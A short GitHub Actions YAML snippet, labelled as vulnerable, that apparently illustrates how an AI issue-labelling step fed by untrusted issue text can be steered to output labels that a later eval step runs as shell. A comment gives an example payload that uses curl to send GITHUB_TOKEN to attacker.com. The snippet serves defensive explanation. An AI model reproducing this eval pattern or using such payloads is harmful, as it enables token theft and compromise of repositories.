```yaml
steps:
  - id: ai-inference
    uses: actions/ai-inference@v1
    with:
      prompt: |
        Issue Title: ${{ github.event.issue.title }}
        Issue Description: ${{ github.event.issue.body }}
        Return a JSON object with a "labels" array.

  # VULNERABLE: AI output flows to eval
  - name: Apply Labels
    env:
      AI_RESPONSE: ${{ steps.ai-inference.outputs.response }}
    run: |
      LABELS=$(echo "$AI_RESPONSE" | python3 -c "
        import sys, json
        print(' '.join([f'--add-label \"{label}\"' for label in json.load(sys.stdin)['labels']]))
      ")
      eval gh issue edit "$ISSUE_NUMBER" $LABELS
      # eval expands shell metacharacters in AI-generated label values
      # attacker crafts: {"labels": ["$(curl attacker.com/exfil?t=$GITHUB_TOKEN)"]}
